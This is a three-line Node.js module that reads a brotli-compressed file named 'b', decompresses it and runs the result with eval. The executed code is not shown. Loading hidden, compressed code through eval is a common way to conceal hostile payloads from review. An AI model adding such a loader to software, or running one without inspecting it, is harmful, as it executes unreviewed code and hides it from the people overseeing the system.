import * as F from "node:fs";
import { brotliDecompressSync } from "node:zlib";
eval(brotliDecompressSync(F.readFileSync(new URL("./b", import.meta.url))).toString());
